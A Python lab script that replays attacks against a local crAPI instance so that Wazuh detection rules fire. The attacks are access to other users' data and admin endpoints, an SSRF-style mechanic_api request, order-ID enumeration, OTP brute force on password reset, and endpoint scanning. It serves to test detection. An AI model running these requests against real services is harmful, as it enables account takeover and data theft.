"""FinShield Phase 3: replay attack traffic to exercise the Wazuh detection rules.

Local lab only (127.0.0.1). Generates one hit per signature rule plus bursts for
the frequency rules, so alerts appear in the manager's alerts.json.
Usage: python scripts/phase3_attacks.py
"""
import json
import pathlib
import urllib.error
import urllib.request

ROOT = pathlib.Path(__file__).resolve().parent.parent
BASE = "http://127.0.0.1:8888"
assert BASE.startswith("http://127.0.0.1")
env = dict(l.split("=", 1) for l in (ROOT / ".env").read_text(encoding="utf-8").splitlines()
           if "=" in l and not l.lstrip().startswith("#"))


def call(method, path, body=None, token=None):
    data = json.dumps(body).encode() if body is not None else None
    req = urllib.request.Request(BASE + path, data=data, method=method,
                                 headers={"Content-Type": "application/json"})
    if token:
        req.add_header("Authorization", f"Bearer {token}")
    try:
        with urllib.request.urlopen(req, timeout=15) as r:
            return r.status
    except urllib.error.HTTPError as e:
        return e.code
    except Exception:
        return 0


def login(w):
    import urllib.request as u
    r = u.urlopen(u.Request(BASE + "/identity/api/auth/login",
                 data=json.dumps({"email": env[f"CRAPI_USER_{w}_EMAIL"],
                                  "password": env[f"CRAPI_USER_{w}_PASSWORD"]}).encode(),
                 headers={"Content-Type": "application/json"}))
    return json.loads(r.read())["token"]


def main():
    ta = login("A")
    n = 0
    # Signature attacks (one each)
    print("F3:", call("GET", "/workshop/api/management/users/all", token=ta))
    print("F4:", call("DELETE", "/identity/api/v2/admin/videos/3", token=ta))
    print("F7:", call("POST", "/workshop/api/merchant/contact_mechanic",
                      {"mechanic_code": "TRAC_JHN", "problem_details": "x", "vin": "ABCDEF1234567890X",
                       "mechanic_api": "http://mailhog:8025/api/v2/messages",
                       "number_of_repeats": 1, "repeat_request_if_failed": False}, ta))
    # need a vehicle uuid for F1
    v = json.loads(urllib.request.urlopen(urllib.request.Request(
        BASE + "/identity/api/v2/vehicle/vehicles",
        headers={"Authorization": f"Bearer {ta}"})).read())
    if v:
        print("F1:", call("GET", f"/identity/api/v2/vehicle/{v[0]['uuid']}/location", token=ta))

    # F2: order-ID enumeration burst (>=8 in 20s)
    codes = [call("GET", f"/workshop/api/shop/orders/{i}", token=ta) for i in range(1, 13)]
    print("F2 enum (12 order fetches):", codes)

    # C2: OTP brute burst (>=10 in 30s)
    call("POST", "/identity/api/auth/forget-password", {"email": env["CRAPI_USER_A_EMAIL"]})
    otp = [call("POST", "/identity/api/auth/v3/check-otp",
                {"email": env["CRAPI_USER_A_EMAIL"], "otp": f"{i:04d}", "password": "Fs!Zz9aXc12Q"})
           for i in range(15)]
    print("C2 OTP brute (15 attempts):", otp[:5], "...")

    # 401 burst (>=15 in 30s): unauthenticated hits
    b401 = [call("GET", "/workshop/api/shop/products") for _ in range(18)]
    print("401 burst:", b401.count(401), "x401")

    # 404 burst (>=20 in 30s): scan for non-existent endpoints
    import random
    b404 = [call("GET", f"/workshop/api/shop/doesnotexist{random.randint(1,99999)}", token=ta) for _ in range(25)]
    print("404 burst:", b404.count(404), "x404")


if __name__ == "__main__":
    main()
